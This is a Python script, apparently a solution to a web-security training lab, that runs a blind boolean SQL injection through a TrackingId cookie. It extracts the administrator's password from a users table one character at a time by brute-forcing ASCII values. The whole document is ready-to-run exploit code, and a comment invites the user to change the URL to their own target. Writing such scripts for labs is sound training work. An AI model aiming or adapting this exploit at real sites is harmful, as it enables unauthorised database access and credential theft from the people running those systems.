import sys
import requests
import urllib3
import urllib

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def sqli_password(url):
    password_extracted = ""
    for i in range(1,21):# adjust according to lenght +1
        for j in range(32,126):
            sqli_payload = "' and (select ascii(substring(password,%s,1)) from users where username='administrator')='%s'--" % (i,j)#use SUBSTRING() for SQL and SUBSTR() for oracle
            sqli_payload_encoded = urllib.parse.quote(sqli_payload)
            cookies = {'TrackingId': '5wBdClE8tg4LV2kE' + sqli_payload_encoded, 'session': 'OkgTz9Yp8JJy4F80rbGO5zymFHU1kcvK'}#change the tacking id and session
            r = requests.get(url, cookies=cookies, verify=False, proxies=proxies)
            if "Welcome" not in r.text:
                sys.stdout.write('\r' + password_extracted + chr(j))
                sys.stdout.flush()
            else:
                password_extracted += chr(j)
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break

def main():
    # CHANGE THIS URL TO YOUR TARGET
    url = "https://0ad200000316cdea80e6dfa900330059.web-security-academy.net/"
    
    print("(+) Retrieving administrator password...")
    print("(+) Target URL:", url)
    sqli_password(url)

if __name__ == "__main__":
    main()
